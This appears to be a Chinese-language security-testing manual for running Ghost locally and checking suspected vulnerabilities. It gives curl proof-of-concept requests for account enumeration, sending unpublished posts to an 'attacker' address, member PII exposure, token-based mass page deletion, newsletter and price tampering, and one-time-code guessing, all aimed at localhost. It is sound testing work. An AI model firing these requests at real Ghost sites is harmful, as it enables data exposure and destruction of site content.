# Ghost 本地运行与高风险问题验证手册

## 1. 当前环境结论

- 仓库存在 `compose.dev.yaml`，推荐优先走 Docker 开发路径。
- 当前机器有 `docker` 和 `docker compose`。
- 当前机器没有 `yarn` 可执行文件。
- 当前仓库还没有 `node_modules`。

这意味着：

- 如果要真正把项目跑起来，最现实的路径是先用 Docker 开发环境。
- 如果要走宿主机 `yarn dev`，需要先安装 Yarn v1 并安装依赖。

## 2. 推荐本地运行路径

### 2.1 优先路径：Docker 开发环境

仓库定义见 [compose.dev.yaml](/Users/lometsj/Documents/llm_tool/Ghost/compose.dev.yaml) 和 [package.json](/Users/lometsj/Documents/llm_tool/Ghost/package.json)。

关键组件：

- Ghost: `http://localhost:2368`
- Mailpit: `http://localhost:8025`
- MySQL: `localhost:3306`
- Redis: `localhost:6379`

推荐启动顺序：

```bash
docker compose -f compose.dev.yaml build
docker compose -f compose.dev.yaml up -d --wait
```

如果构建成功，Ghost 将通过 `ghost-dev-gateway` 暴露在 `http://localhost:2368`。

### 2.2 备用路径：宿主机 Yarn 开发

仓库要求 Yarn v1。当前机器没有 `yarn`，所以先补齐：

```bash
npm install -g yarn@1
yarn
yarn dev
```

这个路径依赖本机安装前端和 monorepo 所有依赖，成本更高，不如 Docker 稳定。

## 3. 启动后的最小初始化

### 3.1 创建管理员

首次启动后，访问：

```text
http://localhost:2368/ghost
```

完成初始化，创建本地管理员账号。

### 3.2 准备认证材料

后续 PoC 最常用的是两种认证：

- `ghost-admin-api-session` Cookie
- Integration Token

建议：

1. 在浏览器登录后台，先从 DevTools 复制 `ghost-admin-api-session`
2. 在 Admin 中创建一个 integration，拿到 Admin API token

后续示例里：

- `ADMIN_COOKIE` 表示 `ghost-admin-api-session=...`
- `INTEGRATION_TOKEN` 表示 `Ghost xxxxx`

## 4. 验证前建议

以下几个验证可能修改内容或触发发送链路，只建议在一次性本地库上做。

推荐先清空并生成测试数据：

```bash
docker exec ghost-dev bash -lc "cd /home/ghost/ghost/core && node index.js generate-data --clear-database --quantities members:100,posts:20 --seed 123"
```

或者仓库脚本：

```bash
docker exec ghost-dev bash -lc "cd /home/ghost && yarn docker:reset:data"
```

如果只想保守验证，优先做只读问题：

- 账户枚举
- 信息暴露
- 公开内容枚举
- 搜索索引暴露

## 5. 高风险问题本地 PoC

### 5.1 后台密码重置账户枚举

目标：确认存在用户和不存在用户返回行为是否不同。

接口：

```text
POST /ghost/api/admin/authentication/password_reset
```

Payload：

```bash
curl -i 'http://localhost:2368/ghost/api/admin/authentication/password_reset/' \
  -H 'Content-Type: application/json' \
  --data '{"password_reset":[{"email":"admin@example.com"}]}'

curl -i 'http://localhost:2368/ghost/api/admin/authentication/password_reset/' \
  -H 'Content-Type: application/json' \
  --data '{"password_reset":[{"email":"not-exists-local@example.com"}]}'
```

观察点：

- 状态码是否不同
- 响应体错误类型是否不同
- Mailpit 中是否出现真实重置邮件

### 5.2 `email_previews` 未发布内容外发

目标：确认后台可把未发布邮件内容发往任意邮箱。

接口：

```text
POST /ghost/api/admin/email_previews/posts/:id
```

先找到一个 post id，然后发送：

```bash
curl -i 'http://localhost:2368/ghost/api/admin/email_previews/posts/POST_ID/' \
  -H 'Cookie: ghost-admin-api-session=ADMIN_COOKIE' \
  -H 'Content-Type: application/json' \
  --data '{"emails":["attacker@local.test"]}'
```

观察点：

- `http://localhost:8025` 中是否收到测试邮件
- 邮件内容是否包含未发布或内部内容

### 5.3 `emails/:id/recipient-failures` PII 暴露

目标：确认后台可直接返回失败成员邮箱、姓名、uuid。

接口：

```text
GET /ghost/api/admin/emails/:id/recipient-failures
```

Payload：

```bash
curl -s 'http://localhost:2368/ghost/api/admin/emails/EMAIL_ID/recipient-failures?include=member,email_recipient' \
  -H 'Cookie: ghost-admin-api-session=ADMIN_COOKIE' | jq
```

观察点：

- 是否返回 `member.email`
- 是否返回 `member.uuid`
- 是否返回 SMTP/provider 失败原因

### 5.4 Integration Token 读取完整页面内容

目标：确认 integration token 可读取后台页面内容、富文本和统计字段。

接口：

```text
GET /ghost/api/admin/pages?limit=all
```

Payload：

```bash
curl -s 'http://localhost:2368/ghost/api/admin/pages/?limit=all' \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' | jq
```

观察点：

- 是否返回 `lexical` / `mobiledoc`
- 是否返回作者、tiers、count 字段

### 5.5 Integration Token 创建公开页面

目标：确认 integration token 可以直接创建并发布页面。

接口：

```text
POST /ghost/api/admin/pages
```

Payload：

```bash
curl -i 'http://localhost:2368/ghost/api/admin/pages/' \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  --data '{
    "pages": [{
      "title": "poc-page",
      "status": "published",
      "lexical": "{\"root\":{\"children\":[],\"direction\":null,\"format\":\"\",\"indent\":0,\"type\":\"root\",\"version\":1}}"
    }]
  }'
```

观察点：

- 是否返回 2xx
- 前台是否可访问新页面

### 5.6 Integration Token 批量删除页面

目标：确认 integration token 可直接批量破坏页面内容。

只建议在临时数据库做。

接口：

```text
DELETE /ghost/api/admin/pages?filter=...
```

Payload：

```bash
curl -i -X DELETE \
  'http://localhost:2368/ghost/api/admin/pages/?filter=status:[draft,published,scheduled]' \
  -H 'Authorization: Ghost INTEGRATION_TOKEN'
```

观察点：

- 是否删除多条页面
- 是否影响关联 revisions / emails

### 5.7 Integration Token 修改 Newsletter

目标：确认 integration token 可停用 newsletter。

接口：

```text
PUT /ghost/api/admin/newsletters/:id
```

Payload：

```bash
curl -i -X PUT \
  'http://localhost:2368/ghost/api/admin/newsletters/NEWSLETTER_ID/' \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  --data '{"newsletters":[{"status":"inactive"}]}'
```

观察点：

- 是否成功停用
- 后台状态是否即时变化

### 5.8 Integration Token 修改 Tier 定价

目标：确认 integration token 可修改 tier 价格或试用。

接口：

```text
PUT /ghost/api/admin/tiers/:id
```

Payload：

```bash
curl -i -X PUT \
  'http://localhost:2368/ghost/api/admin/tiers/TIER_ID/' \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  --data '{"tiers":[{"monthly_price":1,"yearly_price":10,"trial_days":30}]}'
```

观察点：

- 是否接受更新
- Portal 或后台是否显示新价格

### 5.9 后台用户邮箱枚举

目标：确认按邮箱探测后台用户存在性。

接口：

```text
GET /ghost/api/admin/users/email/:email
```

Payload：

```bash
curl -i 'http://localhost:2368/ghost/api/admin/users/email/admin@example.com/' \
  -H 'Cookie: ghost-admin-api-session=ADMIN_COOKIE'

curl -i 'http://localhost:2368/ghost/api/admin/users/email/not-exists@example.com/' \
  -H 'Cookie: ghost-admin-api-session=ADMIN_COOKIE'
```

观察点：

- 状态码是否不同
- 返回体结构是否不同

### 5.10 `members/api/create-stripe-update-session` 会话滥用

目标：确认 member 登录态下可以创建 Stripe update session，并检查返回 URL/绑定关系。

接口：

```text
POST /members/api/create-stripe-update-session
```

Payload：

```bash
curl -i 'http://localhost:2368/members/api/create-stripe-update-session/' \
  -H 'Cookie: members-ssr=MEMBER_COOKIE' \
  -H 'Content-Type: application/json' \
  --data '{}'
```

观察点：

- 是否返回 Stripe session URL
- 该 URL 是否绑定当前 member
- 是否存在可控 return URL

### 5.11 `members/api/send-magic-link` 枚举与滥发

目标：确认 magic link 是否存在存在性差异或发送滥用。

接口：

```text
POST /members/api/send-magic-link
```

Payload：

```bash
curl -i 'http://localhost:2368/members/api/send-magic-link/' \
  -H 'Content-Type: application/json' \
  --data '{"email":"known-member@example.com"}'

curl -i 'http://localhost:2368/members/api/send-magic-link/' \
  -H 'Content-Type: application/json' \
  --data '{"email":"unknown-member@example.com"}'
```

观察点：

- 状态码、文案、耗时是否不同
- Mailpit 是否收到 magic link

### 5.12 `members/api/verify-otc` 验证码尝试边界

目标：确认 OTC 验证是否可被高频试探。

接口：

```text
POST /members/api/verify-otc
```

Payload：

```bash
for code in 000000 111111 123456 654321; do
  curl -i 'http://localhost:2368/members/api/verify-otc/' \
    -H 'Content-Type: application/json' \
    --data "{\"token\":\"PLACEHOLDER_TOKEN\",\"code\":\"$code\"}"
done
```

观察点：

- 是否快速触发限速
- 错误码是否稳定
- 是否存在尝试次数差异

### 5.13 公开 Content API 枚举

目标：确认公开内容和搜索索引可被低成本导出。

Payload：

```bash
curl -s 'http://localhost:2368/ghost/api/content/posts/?key=CONTENT_API_KEY&limit=all' | jq
curl -s 'http://localhost:2368/ghost/api/content/pages/?key=CONTENT_API_KEY&limit=all' | jq
curl -s 'http://localhost:2368/ghost/api/content/search-index/posts/?key=CONTENT_API_KEY' | jq
curl -s 'http://localhost:2368/ghost/api/content/search-index/authors/?key=CONTENT_API_KEY' | jq
```

观察点：

- `?key=` 是否出现在 server log / proxy log
- 是否返回完整 slug、标题、摘要、作者索引

### 5.14 Testmode / 调试接口

这些接口只有在错误暴露到生产时才应验证。

Payload：

```bash
curl -i 'http://localhost:2368/ghost/api/drop'
curl -i 'http://localhost:2368/ghost/api/slow/30'
curl -i 'http://localhost:2368/ghost/api/job/30'
curl -i 'http://localhost:2368/ghost/api/schedule/1/minute/test'
```

观察点：

- 是否可达
- 是否阻塞 worker / request
- 是否触发调试逻辑

## 6. 推荐验证优先级

### P0

- `POST /ghost/api/admin/email_previews/posts/:id`
- `GET /ghost/api/admin/emails/:id/recipient-failures`
- `POST/PUT/DELETE /ghost/api/admin/pages*`
- `POST/PUT /ghost/api/admin/newsletters*`
- `POST /ghost/api/admin/themes/install`
- `POST /ghost/api/admin/themes/upload`
- `PUT /ghost/api/admin/tiers/:id`
- `POST /members/api/create-stripe-update-session`
- `GET /members/api/session`

### P1

- `POST /ghost/api/admin/authentication/password_reset`
- `GET /ghost/api/admin/users/email/:email`
- `POST /members/api/send-magic-link`
- `POST /members/api/verify-otc`
- `GET /ghost/api/content/search-index/*`
- `GET /ghost/api/content/posts`
- `GET /ghost/api/content/pages`

### P2

- `members comments`
- `members feedback`
- `webmentions`
- `tags`
- `roles`
- `snippets`

## 7. 建议的验证产出

每做完一个 PoC，至少记录：

- 请求原文
- 响应状态码
- 响应体摘要
- 是否需要认证
- 是否真实影响机密性 / 完整性 / 可用性
- 若真实存在，最小复现实例

## 8. 现实阻塞

当前这台机器还没有进入可运行状态：

- 没有 `yarn`
- 没有 `node_modules`

所以如果要继续从“手册”推进到“实际本地启动并执行验证”，下一步应做：

```bash
docker compose -f compose.dev.yaml build
docker compose -f compose.dev.yaml up -d --wait
```

然后完成管理员初始化，再按上面的 PoC 顺序执行。
